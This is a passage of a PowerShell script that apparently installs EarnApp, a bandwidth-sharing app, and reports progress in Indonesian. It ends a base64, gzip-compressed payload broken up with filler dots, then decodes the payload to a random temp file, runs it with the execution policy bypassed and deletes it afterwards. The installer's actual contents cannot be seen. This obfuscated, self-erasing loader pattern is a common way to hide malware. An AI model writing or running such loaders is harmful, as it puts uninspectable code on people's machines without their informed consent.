.5eetLYy/klKJWkVL.O0LObO7l/fZz1T1d.ZV95YOV7763CpMbO.4kfT5KQ2FA7dzIkc.f9QU61PKiYFEMklt.tInU
c+qhgEYKPDfR.HUPFBL7W1EKeEkH6.yGJOFaQstKXUgGSJ.PWUB6WLKqTV/WVTw.m/TiULoU5XWgr8dQ.8xIoYjebZ
BxIHaS1.8uVN7+NAXK8PYYtL.QMEb5TJI+m6ktz+B.rlEul9LXPEDnd5rl.LO+e57pZ4MNgD9SR.RlUKsIxdsCIltM
ji.Er1EUv311rum4s4O.SIsNd7nNbuOZqcAT.khXU0I09P+6Ngxtf.U+ShCHVfau5ytXbP.UGuHRbkCv4DKTm9X.hV
oRY7FIpISk54FB.VeGw1cD1YUE2pcXD.NdCNSKXWMkdhqRbd.orJMbt9kZ4WX1pTV.RpgJJy+kTimFi0k/.JOxQLWa
kU+cWiM5N.xoWPZFW6wSZTb8LW.RVKTdVZpsIkz9UiA.Xk23T0SrRGiXMMYb.bwjHQ9ABRVa3qpRc.SDSnid+agf9N
SFcK.jTsJZQfOJS14Ahtk.P2xAhqFa5IdSTBXW.AdUWGL1FkuvLtY3q.ZOsn9gt7+Y4JGGsy.1EQuUD5uqJEbusYF.
+nCrGlICYKGINZyu.RW4Zv2UMcOW1Rzth.oiqVK6fJj30pZWRK.UJGTZ8ewh1b4zNBn.vjVhjwKyO7MpV5dq.gDt0o
0kczDY5xJJq.80PGUlWYSZKZtGG9.yi/ob6Oa+RlOd5Lw.fuKawVIxu0nL8LUX.GpnK8SwiT/tvYDtS.JjMsjLwpQi
JTWncK.EckqpCpWBs45JuW4.auvVUgJoAh9JIx3d.kDlz8yZxP2VQT7ka.OT5ImVuYIvORuR4p.lRLUpxLo6QNRb0k
l.gm9xxGl8rcXDRxyR.9PC+lLwqnWN1LSnf.nS2uZaaB5BVvQDPP.vjOMvS2G3i+Shgpn.N7Ptb7998ub05enR.a3b
cPz5s9Ts9Vkly.66g1zqHkrU3yGJGJ.zTiQ8DNn4ngJ+PC4.oxyKTOApJbrVb3Xy.MD8cO/HQUiRCsJuM.vfDhOzNR
75sTS/w+.8ekcwdLBznVYr33Q.7rU6rCLDMRy/etXZ.67QO2Mft/Pidqbat.jhDig6FBDSqEH1J1.161X1GVHt7u88
YYK.qVbX2V3+UDIXTJ5/.xAIPCbot8jq4S00u.waA0uTQ0rurwQY0I.kC/o88HtUHltU7Ff.NJQjRfrhUSaTDZIx.d
Xo82lGDRJXrZFzA.Kq/QzGePG+F2uh8f.P4J/nuLOqH08Oj6i.sjm7ZYnEY9DcGdP1.+9O/yhFClzIgittg.PemewL
XEtT46HLAa.7mnP+6ebPTRdNwTC.DnhpNFnaZF0U0vbI.e6MCNDxzImaEuak2.i+0/M/0nzA8gr5Fm.JCJu48RWxNL
FuzG0.nukjRW2k+hi4Eybe.8Ftug6FxGdCHgmre.gMsg52gs7m/KT0eq.PyedVU3euRxT63ni.Vu5RuZUYPYYUkOEH
.ZhdcJ/ncCneX57LC.uxtCowAFTbJ3o0jh.iZtB8SCrRmQYi5k4.A6D1pmwHrhQUJy7y.d1qIG22ZHBFRvp06.3jWT
NNgH5NJEGA0V.Z6m5MLCz2eRqKJeO.yl32Jvv/AY4wVERT.gAEA
'@

$uid = [System.Guid]::NewGuid().ToString('N').Substring(0, 8)
$tmp = "$env:TEMP\earnapp-win-$uid.ps1"

try {
    $clean = $PAYLOAD -replace '[\.\s]', ''
    $bytes = [System.Convert]::FromBase64String($clean)
    $msIn  = New-Object System.IO.MemoryStream(, $bytes)
    $gz    = New-Object System.IO.Compression.GZipStream($msIn, [System.IO.Compression.CompressionMode]::Decompress)
    $msOut = New-Object System.IO.MemoryStream
    $gz.CopyTo($msOut)
    $gz.Dispose()
    $msIn.Dispose()
    $decoded = $msOut.ToArray()
    $msOut.Dispose()
    [System.IO.File]::WriteAllBytes($tmp, $decoded)
    Write-Host "[+] Decoded: $($decoded.Length) bytes" -ForegroundColor Green
} catch {
    Write-Host "[!] Decode gagal: $_" -ForegroundColor Red
    Remove-Item $tmp -Force -EA SilentlyContinue
    exit 1
}

Write-Host "[*] Menjalankan installer..." -ForegroundColor Yellow
Write-Host ""

$ErrorActionPreference = "Continue"
try {
    $fwd = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $tmp)
    if ($ProxyInput)       { $fwd += @("-ProxyInput", $ProxyInput) }
    if ($EarnAppToken)     { $fwd += @("-EarnAppToken", $EarnAppToken) }
    if ($AuthMethod)       { $fwd += @("-AuthMethod", $AuthMethod) }
    if ($DeviceName)       { $fwd += @("-DeviceName", $DeviceName) }
    if ($ForceReconfigure) { $fwd += "-ForceReconfigure" }
    if ($NewNode)          { $fwd += "-NewNode" }
    if ($NoKillSwitch)     { $fwd += "-NoKillSwitch" }
    & "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" @fwd
    exit $LASTEXITCODE
} finally {
    Remove-Item $tmp -Force -EA SilentlyContinue
}
